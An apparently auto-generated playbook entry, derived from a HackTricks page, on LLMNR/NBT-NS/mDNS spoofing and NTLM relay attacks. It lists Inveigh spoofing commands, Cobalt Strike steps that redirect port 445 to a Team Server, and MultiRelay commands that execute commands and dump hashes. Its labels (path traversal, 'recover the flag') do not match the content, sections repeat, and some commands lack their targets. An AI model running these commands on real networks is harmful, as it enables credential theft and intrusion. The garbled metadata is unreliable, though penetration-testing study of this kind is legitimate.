# Spoofing LLMNR, NBT-NS, mDNS/DNS and WPAD and Relay Attacks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-76C5956A71A2A31B`
> Repository: shishirsub10/hacktricks
> Original path: generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

LLMNR, NBT-NS, and mDNS: Microsoft and other operating systems use LLMNR and NBT-NS for local name resolution when DNS fails. Similarly, Apple and Linux systems use mDNS. These protocols are susceptible to interception and spoofing due to their unauthenticated, broadcast nature over UDP. Responder can be used to impersonate services by sending forged responses to hosts querying these protocols. Further information on service impersonation using Responder can be found here.

## Concept

LLMNR, NBT-NS, and mDNS: Microsoft and other operating systems use LLMNR and NBT-NS for local name resolution when DNS fails. Similarly, Apple and Linux systems use mDNS. These protocols are susceptible to interception and spoofing due to their unauthenticated, broadcast nature over UDP. Responder can be used to impersonate services by sending forged responses to hosts querying these protocols. Further information on service impersonation using Responder can be found here.

## Objective

Reproduce the documented solution for Spoofing LLMNR, NBT-NS, mDNS/DNS and WPAD and Relay Attacks and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Inveigh
- Inveigh (command 2)
- 445 Port Forwarding and Tunneling
- MultiRelay Operation

## Tools

python, responder

## Phases

### analysis: Inveigh

Inveigh is a tool for penetration testers and red teamers, designed for Windows systems. It offers functionalities similar to Responder, performing spoofing and man-in-the-middle attacks. The tool has evolved from a PowerShell script to a C# binary, with Inveigh and InveighZero as the main versions. Detailed parameters and instructions can be found in the wiki. Inveigh can be operated through PowerShell: Or executed as a C# binary:

```bash
Invoke-Inveigh -NBNS Y -ConsoleOutput Y -FileOutput Y
```

### analysis: Inveigh (command 2)

Inveigh is a tool for penetration testers and red teamers, designed for Windows systems. It offers functionalities similar to Responder, performing spoofing and man-in-the-middle attacks. The tool has evolved from a PowerShell script to a C# binary, with Inveigh and InveighZero as the main versions. Detailed parameters and instructions can be found in the wiki. Inveigh can be operated through PowerShell: Or executed as a C# binary:

```bash
Inveigh.exe
```

### analysis: 445 Port Forwarding and Tunneling

In scenarios where direct network introduction isn't feasible, traffic on port 445 needs to be forwarded and tunneled. Tools like PortBender help in redirecting port 445 traffic to another port, which is essential when local admin access is available for driver loading. PortBender setup and operation in Cobalt Strike:

```bash
Cobalt Strike -> Script Manager -> Load (Select PortBender.cna)

beacon> cd C:\Windows\system32\drivers # Navigate to drivers directory
beacon> upload C:\PortBender\WinDivert64.sys # Upload driver
beacon> PortBender redirect 445 8445 # Redirect traffic from port 445 to 8445
beacon> rportfwd 8445 127.0.0.1 445 # Route traffic from port 8445 to Team Server
beacon> socks 1080 # Establish a SOCKS proxy on port 1080

# Termination commands
beacon> jobs
beacon> jobkill 0
beacon> rportfwd stop 8445
beacon> socks stop
```

### analysis: MultiRelay Operation

MultiRelay is executed from the _/usr/share/responder/tools_ directory, targeting specific IPs or users. These tools and techniques form a comprehensive set for conducting NTLM Relay attacks in various network environments.

```bash
python MultiRelay.py -t  -u ALL # Relay all users
python MultiRelay.py -t  -u ALL -c whoami # Execute command
python MultiRelay.py -t  -u ALL -d # Dump hashes

# Proxychains for routing traffic
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
